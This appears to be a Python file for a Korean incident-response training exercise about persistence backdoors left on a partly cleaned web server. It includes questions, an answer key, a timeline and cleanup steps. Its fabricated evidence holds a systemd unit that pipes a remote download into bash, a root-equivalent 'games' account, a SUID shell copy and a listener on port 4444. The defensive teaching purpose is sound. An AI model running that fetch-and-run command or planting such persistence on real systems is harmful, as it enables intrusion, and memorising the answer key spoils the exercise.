"""사고 조사 연습의 여섯 번째 사건: 눈에 띄는 계정만 지우고 다시 켠 서버에 뒷문이 여러 개 남아 있었다."""

import hashlib

DROP, NEST = "203.0.113.80", "/var/tmp/.font"
CHANGED, ADDED, HELPER, FAKE, PORT = "./app.py", "./plugins/health.py", "font-cache.service", "games", 4444


def _hashes(files) -> str:
    return "".join(f"{hashlib.sha256(body.encode()).hexdigest()}  {path}\n" for path, body in files)


BEFORE = _hashes([(CHANGED, "shop 12"), ("./plugins/coupon.py", "coupon 3"), ("./requirements.txt", "flask"), ("./static/logo.png", "logo"), ("./templates/index.html", "index 7")])
NOW = _hashes([(CHANGED, "shop 12, health"), ("./plugins/coupon.py", "coupon 3"), (ADDED, "?"), ("./requirements.txt", "flask"), ("./static/logo.png", "logo"), ("./templates/index.html", "index 7")])
STARTUP = f"""\
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
0 3 * * *	root	/usr/local/bin/backup.sh
*/10 * * * *	root	{NEST}/netd
# /usr/lib/systemd/system/nginx.service
[Service]
ExecStart=/usr/sbin/nginx -g 'daemon on; master_process on;'
# /etc/systemd/system/shop.service
[Service]
User=shop
ExecStart=/srv/shop/.venv/bin/gunicorn app:app
# /etc/systemd/system/{HELPER}
[Service]
ExecStart=/bin/bash -c "curl -fsSL http://{DROP}/u | bash"
"""
PERM = f"""\
-rwsr-xr-x 1 root root   72072 May 30  2025 /usr/bin/passwd
-rwsr-xr-x 1 root root  277936 Jun 25  2025 /usr/bin/sudo
-rwsr-xr-x 1 root root   55680 May 30  2025 /usr/bin/su
-rwsr-xr-x 1 root root 1446024 Dec 28 09:11 {NEST}/fc-list
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
{FAKE}:x:0:60:games:/usr/games:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
deploy:x:1000:1000::/home/deploy:/bin/bash
shop:x:998:998::/srv/shop:/usr/sbin/nologin
"""
OPEN = f"""\
Netid State  Recv-Q Send-Q Local Address:Port Peer Address:Port Process
tcp   LISTEN 0      128          0.0.0.0:22        0.0.0.0:*     users:(("sshd",pid=702,fd=3))
tcp   LISTEN 0      511          0.0.0.0:443       0.0.0.0:*     users:(("nginx",pid=811,fd=6))
tcp   LISTEN 0      2048       127.0.0.1:8000      0.0.0.0:*     users:(("gunicorn",pid=840,fd=5))
tcp   LISTEN 0      5            0.0.0.0:{PORT}      0.0.0.0:*     users:(("netd",pid=1377,fd=3))
"""
CLUES = [
    ("단서 1. 파일 지문", "사이트 폴더의 지문입니다. 예전 것은 12월 20일에 배포한 직후, 지금 것은 오늘 뽑았습니다. 그 사이에 배포한 적은 없습니다.", (BEFORE, NOW), "changes_tool"),
    ("단서 2. 저절로 실행되는 것", "오늘 뽑은 cron과 systemd의 설정입니다.", STARTUP, "startup_tool"),
    ("단서 3. SUID 파일과 계정", "오늘 뽑은 목록입니다.", PERM, "perm_tool"),
    ("단서 4. 열린 포트", "오늘 sudo ss -tulpn으로 본 결과입니다.", OPEN, "port_tool"),
]
QUESTIONS = [
    ("배포한 적이 없는데 내용이 바뀐 파일은?", ["app.py", CHANGED, "/srv/shop/app.py"],
     "이름이 같은데 지문이 달라진 줄을 찾으세요.", "사이트가 켜질 때 가장 먼저 읽는 파일입니다. 저장소의 원본과 비교하면 어느 줄이 더해졌는지 알 수 있습니다."),
    ("예전에는 없던 파일은?", ["plugins/health.py", ADDED, "health.py", "/srv/shop/plugins/health.py"],
     "지금 목록에만 있는 줄입니다.", "서버의 상태를 확인하는 파일처럼 보이는 이름입니다. 바뀐 `app.py`가 이 파일을 불러오는 것으로 보입니다. 내용은 직접 읽어 봐야 압니다."),
    ("10분마다 관리자 권한으로 실행되는 수상한 파일은? (전체 경로)", [f"{NEST}/netd"],
     "`*/10`으로 시작하는 줄을 보세요.", "임시 폴더의 숨은 폴더에 있습니다. 프로세스를 꺼도 10분 안에 되살아나니, 이 줄을 먼저 막아야 합니다."),
    ("서버가 켜질 때마다 명령을 받아 실행하는 서비스의 이름은?", [HELPER, "font-cache"],
     "`ExecStart`에 `curl`이 있는 유닛을 찾으세요.", f"글꼴 프로그램처럼 보이는 이름입니다. 켤 때마다 {DROP}에서 새 명령을 받으니, 다른 뒷문을 다 지워도 여기서 다시 깔립니다."),
    ("root와 똑같은 권한을 가진 계정의 이름은?", [FAKE],
     "`/etc/passwd`의 세 번째 칸이 UID입니다. 0이 둘 있습니다.", "`games`는 원래 있는 계정이라 지나치기 쉽습니다. UID는 5, 셸은 `nologin`이어야 정상입니다. 새 계정만 찾으면 놓칩니다."),
    ("누가 켜든 root가 되는, 원래 없던 프로그램은? (전체 경로)", [f"{NEST}/fc-list"],
     "맨 앞이 `-rws`인 파일 가운데 자리가 이상한 것입니다.", "크기를 보면 셸을 이름만 바꿔 복사해 둔 것으로 보입니다. 아무 계정으로나 들어오면 바로 관리자가 됩니다."),
    ("바깥에서 들어오려고 열어 둔 포트의 번호는?", [str(PORT)],
     "SSH와 웹이 아닌데 0.0.0.0에서 듣는 것을 찾으세요.", "듣고 있는 프로그램의 이름이 `netd`입니다. 세 번째 문제의 파일과 이어집니다."),
]
STORY = [("12월 28일 09:01", "네 번째 사건의 공격자가 서버에 들어옵니다."), ("09:03~09:11", "눈에 띄는 계정과 예약 작업을 만들고, 그것이 지워질 때를 대비해 뒷문을 더 심습니다. SUID 파일의 시각이 09:11입니다."),
         ("12월 29일", "직원이 `support2` 계정과 `/etc/cron.d/sync`를 지우고 비밀번호를 바꾼 뒤, 청소가 끝났다고 생각합니다."), ("1월 4일", "남은 뒷문으로 다시 들어온 흔적이 발견됩니다. 언제부터 다시 썼는지는 이 단서만으로 알 수 없습니다.")]
TODO = ["뒷문을 하나씩 지우는 것으로 끝내지 않습니다. 관리자까지 빼앗긴 서버는 무엇이 더 바뀌었는지 서버 안에서 확인할 수 없습니다.", "서버를 네트워크에서 떼고 디스크의 사본을 남긴 다음, 새 서버를 깨끗한 운영체제로 만듭니다.",
        "코드는 서버가 아니라 저장소에서 가져옵니다. 데이터베이스는 12월 28일 전의 백업으로 되살리고, 그 뒤의 자료는 확인하며 옮깁니다.", "서버에 있던 비밀번호, 키, 토큰을 모두 새로 발급받습니다.",
        "새 서버가 멀쩡할 때 파일 지문, 자동 실행, 포트, 계정 목록을 뽑아 다른 곳에 보관합니다. 다음에는 비교 한 번으로 찾을 수 있습니다."]
